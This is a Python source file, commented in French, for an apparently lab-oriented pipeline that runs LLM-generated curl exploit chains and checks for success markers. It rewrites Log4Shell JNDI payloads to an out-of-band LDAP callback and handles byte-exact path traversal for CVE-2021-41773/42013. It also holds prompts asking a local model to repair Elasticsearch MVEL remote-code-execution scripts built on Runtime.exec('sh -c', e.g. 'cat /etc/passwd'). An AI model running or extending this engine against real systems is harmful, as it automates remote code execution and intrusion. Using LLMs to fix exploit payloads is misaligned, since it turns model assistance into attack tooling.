import json
import os
import re
import shlex
import subprocess
import sys
import time
from urllib.parse import urlsplit, urlunsplit

import requests
import llm_backend as _llm
import copy


def _rewrite_jndi_oob(s: str, callback: str) -> str:
    """Réécrit ${jndi:...} vers le listener OOB local (callback =
    hôte:port/jeton), pour confirmer les RCE aveugles via un oracle
    out-of-band plutôt qu'une réponse HTTP directe."""
    if not s or "${jndi:" not in s:
        return s
    out, i = [], 0
    while True:
        k = s.find("${jndi:", i)
        if k < 0:
            out.append(s[i:]); break
        out.append(s[i:k])
        depth, j = 0, k
        while j < len(s):
            if s[j] == "{": depth += 1
            elif s[j] == "}":
                depth -= 1
                if depth == 0: break
            j += 1
        out.append("${jndi:ldap://" + callback + "}")
        i = j + 1
    return "".join(out)


OLLAMA = os.environ.get("LLM_BASE_URL", "http://localhost:11434").rstrip("/") + "/api/generate"

DEP_PROMPT = """You are analyzing a sequence of HTTP commands. The previous command returned:
---
{response}
---

The next command is:
  {next_cmd}

The next command may contain a hardcoded placeholder value (like a node name, id, or token) that should be replaced with the actual value from the response above. The hardcoded value and the real value ARE DIFFERENT - the hardcoded value is a default or wrong value, and the correct value must be read from the response.

For example: if the command contains "nonode@nohost" but the response contains {{"all_nodes":["ACTUAL_NODE@ACTUAL_HOST"]}}, then STALE=nonode@nohost and VALEUR=ACTUAL_NODE@ACTUAL_HOST.

Reply ONLY in this exact format:
EXTRAIRE=oui | STALE=<hardcoded value in command to replace> | CHEMIN=<json path, e.g. all_nodes.0> | VALEUR=<real value from response>
or if nothing to replace:
EXTRAIRE=non"""


def _navigate(data, path):
    cur = data
    for part in path.split("."):
        if isinstance(cur, list):
            cur = cur[int(part)]
        elif isinstance(cur, dict):
            cur = cur[part]
        else:
            raise KeyError(part)
    return cur


def _unescape_quotes_if_broken(payload_str):
    """Si payload_str est deja du JSON valide, ne rien changer (un \" y est
    un echappement JSON legitime). Sinon, un backslash suivi d'un guillemet
    simple ou double n'a aucune syntaxe legitime (XML, texte, formulaires) :
    c'est systematiquement un reliquat d'echappement shell rate du LLM."""
    try:
        json.loads(payload_str)
        return payload_str
    except Exception:
        return payload_str.replace("\\'", "'").replace('\\"', '"')


def curl_to_request(cmd):
    """Traduit une commande curl en (method, url, headers, data, auth, want_headers).
    Extraction tolerante : ne tokenize pas via shlex (qui applique les regles
    d'echappement shell POSIX), car le LLM ne produit pas toujours du shell
    valide (ex: \\' a l'interieur d'un payload entre guillemets simples, qui
    ferme la chaine prematurement en POSIX)."""
    # Extraire le payload d'abord, et chercher methode/URL/headers SEULEMENT
    # en dehors de son empan : un payload XML/JSON contient souvent ses
    # propres URLs (namespaces, schemas), qui ne doivent jamais etre
    # confondues avec la cible reelle, quel que soit l'ordre des arguments
    # dans la commande curl generee par le LLM (cible avant OU apres -d).
    data = None
    cmd_outside = cmd
    m_dataflag = re.search(r"--data-binary\b|--data-raw\b|--data\b|-d\b", cmd)
    if m_dataflag:
        i = m_dataflag.end()
        while i < len(cmd) and cmd[i] == ' ':
            i += 1
        if i < len(cmd) and cmd[i] in ("'", '"'):
            quote = cmd[i]
            start = i + 1
            positions = [p for p in range(len(cmd) - 1, start - 1, -1) if cmd[p] == quote]
            chosen = None
            for end in positions:
                if end <= start:
                    continue
                rest = cmd[end + 1:].lstrip()
                if rest == "" or rest.startswith("-"):
                    chosen = end
                    break
            if chosen is None and positions:
                chosen = positions[0]
            if chosen is not None:
                data = _unescape_quotes_if_broken(cmd[start:chosen])
                cmd_outside = cmd[:m_dataflag.start()] + cmd[chosen + 1:]
    method = "GET"
    m_method = re.search(r"(?:-X|--request)\s+(\S+)", cmd_outside)
    if m_method:
        method = m_method.group(1)
    url = None
    m_url = re.search(r"https?://[^\s'\"]+", cmd_outside)
    if m_url:
        url = m_url.group(0)
    headers = {}
    for m_h in re.finditer(r"(?:-H|--header)\s+(['\"])(.*?)\1", cmd_outside, re.DOTALL):
        h = m_h.group(2)
        if ":" in h:
            k, _, v = h.partition(":")
            headers[k.strip()] = v.strip()
    if data is not None and method == "GET":
        method = "POST"
    want_headers = bool(re.search(r"(?:-i|--include)\b", cmd_outside))
    # extraire les credentials user:pass@ de l'URL pour requests
    auth = None
    if url:
        parts = urlsplit(url)
        if "@" in parts.netloc:
            creds, host = parts.netloc.rsplit("@", 1)
            if ":" in creds:
                auth = tuple(creds.split(":", 1))
            url = urlunsplit((parts.scheme, host, parts.path, parts.query, parts.fragment))
    return method, url, headers, data, auth, want_headers


def _run_curl_argv(method, url, headers, data, auth):
    """Execute curl via subprocess.run(argv, shell=False).
    Preserves raw URL bytes (no requests/urllib3 re-encoding of % sequences)
    and avoids shell parsing entirely (no escaping risk on the payload).
    Used for path traversal CVEs that require byte-exact URL transmission.
    """
    argv = ["curl", "-s", "-i", "--path-as-is", "-X", method, url]
    for k, v in (headers or {}).items():
        argv += ["-H", f"{k}: {v}"]
    if data is not None:
        argv += ["--data-raw", data]
    if auth:
        argv += ["-u", f"{auth[0]}:{auth[1]}"]
    # Avant, seules les URL %2e/%2f/%25/../ litterales passaient ici,
    # un sous-ensemble rare. Depuis que la detection d'encodage est generique
    # (toute URL %XX), ce chemin est exerce beaucoup plus souvent -- et une
    # exception non rattrapee ici (timeout reseau, curl absent, etc.) plantait
    # tout le pipeline au lieu d'etre traitee comme un echec de requete normal,
    # exactement comme le fait deja le chemin requests plus bas dans cette
    # meme fonction. Observe en live sur CVE-2021-42013 (RCE via /bin/sh,
    # TimeoutExpired apres 60s -> crash complet du process Python).
    try:
        # errors="replace" : une reponse d'exploit (RCE, traversal) peut
        # contenir des octets non-UTF8 (binaire, encodage casse par le
        # serveur). Sans ca, subprocess leve UnicodeDecodeError et on perd
        # toute la preuve au lieu de recuperer le texte lisible qui reste.
        proc = subprocess.run(argv, shell=False, capture_output=True, text=True,
                       encoding="utf-8", errors="replace", timeout=60)
        return proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        return "[TIMEOUT]"
    except Exception as e:
        return f"[ERROR] {e}"


def run_request(cmd):
    """Execute une commande curl.
    Toute URL avec un encodage pourcent (%XX) ou un '../' litteral : subprocess
    curl pour preserver l'URL exacte, y compris le double encodage (ex:
    CVE-2021-42013/41773, '.%%32%65/' qui decode en '%2e' puis en '.' seulement
    au deuxieme passage cote serveur -- aucune sous-chaine '%2e' litterale
    n'apparait avant cette resolution, donc un filtre par sous-chaines connues
    (%2e, %2f, %25) ne la detecte pas).
    Autres cas : requests (pas de subprocess, pas d echappement shell)."""
    _cb = os.environ.get("OOB_CALLBACK")
    if _cb and "${jndi:" in cmd:
        cmd = _rewrite_jndi_oob(cmd, _cb)
        print(f"      [OOB] callback réécrit dans la requête -> ldap://{_cb}")
    method, url, headers, data, auth, want_headers = curl_to_request(cmd)
    if not url:
        # Pas d'URL parseable : fallback argv best-effort (cmd brut tokenise)
        try:
            _argv = shlex.split(cmd)
        except Exception:
            _argv = cmd.split()
        proc = subprocess.run(_argv, shell=False, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=60)
        return proc.stdout + proc.stderr
    # Fallback argv pour tout encodage pourcent : requests/urllib3 re-encode
    # ou normalise les % silencieusement, ce qui casse n'importe quel exploit
    # dependant d'un encodage exact (simple ou double). On detecte la FORME
    # (regex %XX generique), pas une liste fermee de sous-chaines connues :
    # subprocess.run(argv, shell=False) envoie les octets bruts sans re-encodage.
    # Payload JNDI (Log4Shell, oracle OOB) : chemin curl byte-exact, car requests
    # ré-encode ${...} et log4j ne verrait plus un lookup JNDI valide.
    if "${jndi:" in (url or "") or "${jndi:" in (data or ""):
        return _run_curl_argv(method, url, headers, data, auth)
    _url_low = url.lower()
    if __import__("re").search(r'%[0-9a-f]{2}', _url_low) or '../' in _url_low:
        return _run_curl_argv(method, url, headers, data, auth)
    if data:
        try:
            json.loads(data)
        except Exception:
            fixed, i = [], 0
            while i < len(data):
                if data[i] == '[':
                    end = data.find(']', i)
                    if end > i and '"' in data[i:end+1] and '\\"' not in data[i:end+1]:
                        inner = data[i+1:end].replace('"', '\\"')
                        fixed.append('[' + inner + ']')
                        i = end + 1
                        continue
                fixed.append(data[i])
                i += 1
            candidate = ''.join(fixed)
            try:
                json.loads(candidate)
                data = candidate
                print("      [payload JSON reparé (arrays)]")
            except Exception:
                # JSON toujours invalide : correction agentique via LLM
                try:
                    _fix_p = (
                        "The following JSON payload is invalid because it contains unescaped double quotes inside a string value.\n"
                        "Fix ONLY the JSON so it becomes valid.\n"
                        "Rules:\n"
                        "- Escape all double quotes inside JSON string values with \\\\.\n"
                        "- Do not change the structure, just fix the escaping.\n"
                        "- Return ONLY the corrected JSON, nothing else.\n\n"
                        "INVALID JSON PAYLOAD:\n" + data
                    )
                    _model = os.environ.get("PIPELINE_MODEL", "qwen2.5:7b")
                    _r3 = _llm.post(OLLAMA, json={"model": _model, "prompt": _fix_p, "stream": False, "options": {"temperature": 0.0}}, timeout=120)
                    _fixed_data = _r3.json()["response"].strip().strip("`").strip()
                    if _fixed_data.startswith("{") or _fixed_data.startswith("["):
                        json.loads(_fixed_data)  # valide
                        data = _fixed_data
                        print("      [payload JSON corrigé par LLM]")
                except Exception:
                    pass  # echec silencieux, on envoie le data invalide
    if data and 'Content-Type' not in headers:
        stripped = data.strip()
        if stripped.startswith('{') or stripped.startswith('['):
            headers['Content-Type'] = 'application/json'
    try:
        resp = requests.request(
            method=method,
            url=url,
            headers=headers,
            data=data.encode('utf-8') if data else None,
            auth=auth,
            allow_redirects=True,
            timeout=60,
            verify=False,
        )
        if want_headers:
            hdr_block = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
            return f"HTTP {resp.status_code}\n{hdr_block}\n\n{resp.text}"
        return resp.text
    except requests.exceptions.Timeout:
        return "[TIMEOUT]"
    except Exception as e:
        return f"[ERROR] {e}"

def ask_dependency(response, next_cmd, model):
    prompt = DEP_PROMPT.format(response=response[:800], next_cmd=next_cmd)
    r = _llm.post(OLLAMA, json={"model": model, "prompt": prompt, "stream": False, "options": {"temperature": 0.0}}, timeout=600)
    raw = re.sub(r"<think>.*?</think>", "", r.json()["response"], flags=re.DOTALL).strip()
    return raw


def parse_suggestion(raw):
    if re.search(r"EXTRAIRE\s*=\s*non", raw, re.IGNORECASE):
        return None
    chemin = re.search(r"CHEMIN\s*=\s*([^\s|]+)", raw)
    valeur = re.search(r"VALEUR\s*=\s*(.+?)\s*$", raw, re.MULTILINE)
    stale = re.search(r"STALE\s*=\s*(.+?)\s*[|$]", raw)
    if chemin and valeur:
        return {"chemin": chemin.group(1).strip(),
                "valeur": valeur.group(1).strip().strip('"').strip("'"),
                "stale": stale.group(1).strip().strip('"').strip("'") if stale else None}
    return None


def validate_and_normalize(suggestion, response):
    # le corps peut etre precede de headers ; on tente de parser la partie JSON
    body = response
    if response.startswith("HTTP "):
        body = response.split("\n\n", 1)[-1]
    try:
        data = json.loads(body)
    except Exception:
        return None
    chemin, valeur = suggestion["chemin"], suggestion["valeur"]
    stale = suggestion.get("stale")
    for candidate in [chemin, chemin + ".0"]:
        try:
            got = _navigate(data, candidate)
            if isinstance(got, str) and got == valeur and not (stale and re.match(r"^\d{1,3}(\.\d{1,3}){3}:\d+$", stale)):
                return (candidate, valeur, stale)
        except Exception:
            continue
    return None


def check_success(success, last_response, compose_file):
    marker = success.get("marker", "")
    where = success.get("where", "last_response")
    if where == "last_response":
        ok = marker in (last_response or "")
        return (ok, "reseau", f"marqueur '{marker}' {'trouve' if ok else 'absent'}")
    if where == "container_file":
        try:
            proc = subprocess.run(["docker", "compose", "-f", compose_file, "exec", "-T",
                success.get("container_service", ""), "cat", success.get("path", "")],
                capture_output=True, text=True, timeout=30)
            ok = marker in proc.stdout
            return (ok, "labo", f"marqueur '{marker}' {'trouve' if ok else 'absent'} (contenu: {proc.stdout.strip()[:80]})")
        except Exception as e:
            return (None, "labo", f"echec verif conteneur: {e}")
    return (None, "inconnu", where)


def run(commands, success, model, compose_file=None, verbose=True):
    store = {}
    last_response = ""
    all_responses = ""
    applied = []
    i = 0
    while i < len(commands):
        def repl(m):
            return store.get(m.group(1).strip(), m.group(0))
        resolved = re.sub(r"\{\{\s*([^}]+?)\s*\}\}", repl, commands[i])
        if verbose:
            print(f"[etape {i}] {resolved}")
        last_response = run_request(resolved)
        # Retry agentique : erreur de parsing (JSON ou MVEL/script)
        _has_parse_err = (
            "JsonParseException" in last_response
            or "CompileException" in last_response
            or ("\"status\" : 400" in last_response and "ParseException" in last_response)
        )
        if _has_parse_err:
            if verbose:
                print(f"  [etape {i}: erreur parsing detectee - retry LLM]")
            _has_mvel = "CompileException" in last_response or "script_fields" in resolved
            if _has_mvel:
                # Strategie : extraire le script MVEL du payload JSON, demander au LLM
                # de corriger UNIQUEMENT le script (tache simple), puis reconstruire.
                _mvel_script = None
                _mvel_key_path = None
                _pj = None
                try:
                    _d_m = re.search(r"-d '(\{.*\})'", resolved, re.DOTALL)
                    if _d_m:
                        _raw_payload = _d_m.group(1)
                        # Tenter de parser directement
                        try:
                            _pj = json.loads(_raw_payload)
                        except Exception:
                            # JSON invalide (ex: exec("id") avec guillemets non echappes)
                            # Demander au LLM de corriger le JSON uniquement
                            _jp = (
                                "The following is an invalid JSON payload (from a curl -d argument).\n"
                                "Fix ONLY the JSON escaping so it becomes valid JSON.\n"
                                "Rules:\n"
                                "- Do NOT change the logic or structure.\n"
                                "- In MVEL scripts, exec(\"cmd\") with literal string must become exec(new String[]{\"cmd\"})\n"
                                "  to avoid unescaped quotes inside JSON.\n"
                                "- Return ONLY the fixed JSON object, nothing else.\n\n"
                                "INVALID JSON:\n" + _raw_payload
                            )
                            _rfix = _llm.post(OLLAMA, json={"model": model, "prompt": _jp, "stream": False, "options": {"temperature": 0.0}}, timeout=120)
                            _fixed_payload = _rfix.json()["response"].strip().strip("`").strip()
                            if _fixed_payload.startswith("{"):
                                try:
                                    _pj = json.loads(_fixed_payload)
                                    if verbose:
                                        print("  [payload JSON corrige pour extraction MVEL]")
                                except Exception:
                                    pass
                        if _pj is not None:
                            # Cherche script_fields.*script
                            for _k, _v in _pj.get("script_fields", {}).items():
                                if isinstance(_v, dict) and "script" in _v:
                                    _mvel_script = _v["script"]
                                    _mvel_key_path = (_k,)
                                    break
                except Exception:
                    pass
                if _mvel_script:
                    _fix_prompt = (
                        "Fix this MVEL/Java script so it executes a shell command and returns its output.\n"
                        "It will run inside Elasticsearch 1.x script_fields (MVEL engine).\n"
                        "\n"
                        "RULES (mandatory):\n"
                        "1. To run a command, use: Runtime.getRuntime().exec(new String[]{\"sh\",\"-c\",\"CMD\"})\n"
                        "   where CMD is the actual command (e.g. id, uname, cat /etc/passwd).\n"
                        "2. To read the output: wrap with new java.util.Scanner(...).useDelimiter(\"\\\\A\").next()\n"
                        "3. The script must be a single Java/MVEL expression that returns a String.\n"
                        "4. Do NOT use ProcessBuilder. Do NOT use exec(\"cmd\") with a plain string literal.\n"
                        "\n"
                        "CORRECT TEMPLATE (adapt CMD only):\n"
                        "new java.util.Scanner(Runtime.getRuntime().exec(new String[]{\"sh\",\"-c\",\"CMD\"}).getInputStream()).useDelimiter(\"\\\\A\").next()\n"
                        "\n"
                        "The broken script tried to run this command (extract it and use it as CMD):\n"
                        + _mvel_script + "\n\n"
                        "Return ONLY the corrected single-line MVEL expression. No imports, no explanation, no markdown."
                    )
                    _r2 = _llm.post(OLLAMA, json={"model": model, "prompt": _fix_prompt, "stream": False, "options": {"temperature": 0.0}}, timeout=120)
                    _fixed_script = _r2.json()["response"].strip().strip("`").strip().splitlines()[0].strip()
                    if verbose:
                        print(f"  [MVEL script corrige: {_fixed_script[:150]}]")
                    # Envoyer directement via _run_curl_argv (bypasse shlex/quoting)
                    try:
                        if _pj is not None:
                            _pj2 = copy.deepcopy(_pj)
                            for _k2 in _pj2.get("script_fields", {}):
                                if "script" in _pj2["script_fields"][_k2]:
                                    _pj2["script_fields"][_k2]["script"] = _fixed_script
                                    break
                            _new_payload = json.dumps(_pj2, separators=(",", ":"))
                            json.loads(_new_payload)  # valide
                            _mm = re.search(r"(?:-X|--request)\s+(\S+)", resolved)
                            _meth = _mm.group(1) if _mm else "POST"
                            _murl = re.search(r"https?://[^ ]+", resolved)
                            _murl_str = _murl.group(0).strip("'\"") if _murl else ""
                            _mhdrs = {}
                            for _mh in re.finditer(r"-H ['\"](.*?)['\"](\s|$)", resolved):
                                _hv = _mh.group(1)
                                if ":" in _hv:
                                    _hk, _hvv = _hv.split(":", 1)
                                    _mhdrs[_hk.strip()] = _hvv.strip()
                            if verbose:
                                print(f"  [MVEL direct: {_meth} {_murl_str}]")
                            _resp2 = _run_curl_argv(_meth, _murl_str, _mhdrs, _new_payload, None)
                            _still_err = ("CompileException" in _resp2 or "JsonParseException" in _resp2
                                          or ('"status" : 400' in _resp2 and "ParseException" in _resp2))
                            if not _still_err:
                                last_response = _resp2
                                if verbose:
                                    print(f"  [MVEL retry OK: {_resp2[:200]}]")
                            else:
                                if verbose:
                                    print(f"  [MVEL retry KO: {_resp2[:200]}]")
                            _fixed = ""
                        else:
                            _fixed = ""
                    except Exception as _rebuild_e:
                        if verbose:
                            print(f"  [echec MVEL direct: {_rebuild_e}]")
                        _fixed = ""
                else:
                    _fixed = ""
            else:
                _fix_prompt = (
                    "A curl command failed with a JSON parse error.\n"
                    "Fix the -d payload so it is valid JSON by escaping all double quotes inside string values with \\\".\n"
                    "Keep single-quote shell delimiters unchanged.\n"
                    "Return ONLY the fixed curl command, nothing else.\n\n"
                    "FAILED COMMAND:\n" + resolved + "\n\n"
                    "ERROR (first 300 chars):\n" + last_response[:300]
                )
            # Bloc non-MVEL : _fix_prompt defini dans le else ci-dessus
            if not _has_mvel:
                _r2 = _llm.post(OLLAMA, json={"model": model, "prompt": _fix_prompt, "stream": False, "options": {"temperature": 0.0}}, timeout=120)
                _fixed_raw = _r2.json()["response"].strip()
                if verbose:
                    print(f"  [retry LLM reponse brute: {_fixed_raw[:200]}]")
                _fixed = ""
                for _line in _fixed_raw.splitlines():
                    _l = _line.strip().strip("`").strip()
                    if _l.startswith("curl"):
                        _fixed = _l
                        break
                if not _fixed:
                    _fixed = _fixed_raw.strip().strip("`").strip()
            if _fixed.startswith("curl"):
                if verbose:
                    print(f"  [retry cmd: {_fixed[:120]}]")
                _resp2 = run_request(_fixed)
                _still_err = ("JsonParseException" in _resp2 or "CompileException" in _resp2
                              or ("\"status\" : 400" in _resp2 and "ParseException" in _resp2))
                if not _still_err:
                    resolved = _fixed
                    last_response = _resp2
                    if verbose:
                        print(f"  [retry OK: {_resp2[:150]}]")
                else:
                    if verbose:
                        print(f"  [retry: toujours KO]")
        # Correction agentique : index ES vide detecte + script dans la commande.
        # En Elasticsearch, script_fields ne s execute que si l index a des documents.
        if ('"total" : 0' in last_response and '"hits" : [ ]' in last_response
                and ("script" in resolved or "script_fields" in resolved)):
            _url_pat = re.search(r"https?://[^/ ]+", resolved)
            if _url_pat:
                _base = re.sub(r"/_search.*", "", _url_pat.group(0))
                _doc_url = _base.rstrip("/") + "/testindex/doc/"
                _insert_data = '{"probe":"test"}'
                _insert_cmd = ("curl -s -XPOST '" + _doc_url + "'"
                               " -H 'Content-Type: application/json'"
                               " -d " + repr(_insert_data))
                if verbose:
                    print("  [index vide detecte - insertion doc]")
                _ins_resp = run_request(_insert_cmd)
                if verbose:
                    print("  [insertion: " + _ins_resp[:80] + "]")
                if '"_id"' in _ins_resp or '"created"' in _ins_resp:
                    _fixed_cmd = re.sub(
                        r"/_search",
                        "/testindex/_search",
                        resolved,
                        count=1
                    )
                    if verbose:
                        print("  [replay sur testindex/_search]")
                    last_response = run_request(_fixed_cmd)
                    if verbose:
                        print("  [replay: " + last_response[:200] + "]")
        all_responses += last_response
        # Attente active du retablissement apres une etape de redemarrage
        # (reboot/restart) : robuste a la lenteur CPU. Generale, non specifique a un CVE.
        if any(w in resolved.lower() for w in ["reboot", "restart", "shutdown"]):
            _mw = re.search(r"https?://[^/ ]+", resolved)
            _basew = _mw.group(0) if _mw else None
            if verbose:
                print("  [attente retablissement service apres redemarrage (max 60s)...]")
            for _att in range(30):
                time.sleep(2)
                if not _basew:
                    continue
                try:
                    requests.get(_basew, timeout=2)
                    if verbose:
                        print("  [service retabli apres %ds]" % ((_att+1)*2))
                    break
                except Exception:
                    continue
        if i + 1 < len(commands) and last_response.strip():
            raw = ask_dependency(last_response, commands[i + 1], model)
            sugg = parse_suggestion(raw)
            if sugg:
                valid = validate_and_normalize(sugg, last_response)
                if valid:
                    chemin, valeur, stale = valid
                    var = "auto%d" % i
                    store[var] = valeur
                    to_replace = valid[2] if valid[2] else valeur
                    if not to_replace or to_replace not in commands[i + 1]:
                        i += 1
                        continue
                    commands[i + 1] = commands[i + 1].replace(to_replace, "{{%s}}" % var)
                    applied.append({"etape": i, "chemin": chemin, "valeur": valeur,
                                    "cible": i + 1, "var": var})
                    if verbose:
                        print(f"  [LLM] dependance validee : {valeur} <- {chemin}, reinjectee en etape {i+1}")
        i += 1
    ok, mode, detail = check_success(success, all_responses, compose_file)
    if verbose:
        print(f"\n[succes] mode={mode} : {detail}")
    return {"ok": ok, "mode": mode, "store": store, "dependances": applied, "last_response_text": last_response, "all_responses_text": all_responses}


if __name__ == "__main__":
    spec = json.load(open(sys.argv[1]))
    model = next((a for a in sys.argv[2:] if not a.startswith("--")), "qwen2.5:7b")
    compose = None
    for a in sys.argv:
        if a.startswith("--compose="):
            compose = a.split("=", 1)[1]
    print(f"=== stateful_auto (requests) | modele: {model} ===\n")
    result = run([s["cmd"] if isinstance(s, dict) else s for s in spec.get("commands", spec.get("steps", []))], spec["success"], model, compose)
    print("\n=== RESULTAT ===")
    print("verdict:", result["ok"], "| mode:", result["mode"])
    print("dependances auto-detectees:", json.dumps(result["dependances"], ensure_ascii=False))
